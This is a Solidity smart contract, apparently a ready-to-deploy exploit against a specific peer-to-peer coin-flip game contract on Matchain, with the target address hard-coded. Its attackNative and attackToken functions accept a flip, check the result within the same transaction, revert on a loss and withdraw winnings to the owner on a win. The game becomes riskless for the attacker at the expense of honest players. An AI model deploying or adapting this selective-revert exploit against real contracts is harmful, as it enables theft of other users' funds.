// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20Min {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

interface ICoinFlipGame {
    struct Flip {
        address creator;
        address acceptor;
        uint256 amount;
        address winner;
        bool resolved;
        uint256 createdAt;
        bool cancelled;
        address tokenAddress;
        bool creatorUsedSession;
        bool acceptorUsedSession;
    }

    function acceptFlip(uint256 flipId) external payable;
    function getFlip(uint256 flipId) external view returns (Flip memory);
    function withdraw(address tokenAddress) external;
    function pendingWithdrawals(address user, address token) external view returns (uint256);
}

/// @notice Selective-revert acceptor helper for P2PFlip (Matchain, chain 698).
/// @dev Only the deployer (owner) can call attack functions. On a losing outcome it reverts,
///      rolling back acceptFlip and keeping the owner's stake. On a winning outcome it resolves,
///      withdraws the payout and forwards all proceeds to owner. No funds are left in the helper.
contract SelectiveAcceptor {
    ICoinFlipGame public constant GAME = ICoinFlipGame(0xb71348d7035bC86bbb82471d2963789863E64b60);
    address public immutable owner;

    error Lost();
    error NotOwner();
    error Inactive();
    error WrongToken();
    error Mismatch();

    constructor() {
        owner = msg.sender;
    }

    receive() external payable {}

    function attackNative(uint256 flipId) external payable {
        if (msg.sender != owner) revert NotOwner();
        ICoinFlipGame.Flip memory f = GAME.getFlip(flipId);
        if (f.tokenAddress != address(0)) revert WrongToken();
        if (f.resolved || f.cancelled || f.acceptor != address(0)) revert Inactive();
        if (msg.sender == f.creator) revert Mismatch();
        if (msg.value != f.amount) revert Mismatch();
        GAME.acceptFlip{value: f.amount}(flipId);
        ICoinFlipGame.Flip memory r = GAME.getFlip(flipId);
        if (r.winner != address(this)) revert Lost();
        GAME.withdraw(address(0));
        (bool ok,) = payable(owner).call{value: address(this).balance}("");
        if (!ok) revert Mismatch();
    }

    function attackToken(uint256 flipId, address token) external {
        if (msg.sender != owner) revert NotOwner();
        ICoinFlipGame.Flip memory f = GAME.getFlip(flipId);
        if (f.tokenAddress != token) revert WrongToken();
        if (f.resolved || f.cancelled || f.acceptor != address(0)) revert Inactive();
        if (msg.sender == f.creator) revert Mismatch();
        IERC20Min(token).transferFrom(msg.sender, address(this), f.amount);
        IERC20Min(token).approve(address(GAME), f.amount);
        GAME.acceptFlip(flipId);
        ICoinFlipGame.Flip memory r = GAME.getFlip(flipId);
        if (r.winner != address(this)) revert Lost();
        GAME.withdraw(token);
        uint256 bal = IERC20Min(token).balanceOf(address(this));
        IERC20Min(token).transfer(owner, bal);
    }

    /// @notice Recover force-sent funds (not expected in normal operation).
    function sweep(address token) external {
        if (msg.sender != owner) revert NotOwner();
        if (token == address(0)) {
            (bool ok,) = payable(owner).call{value: address(this).balance}("");
            require(ok, "native sweep");
        } else {
            IERC20Min(token).transfer(owner, IERC20Min(token).balanceOf(address(this)));
        }
    }
}
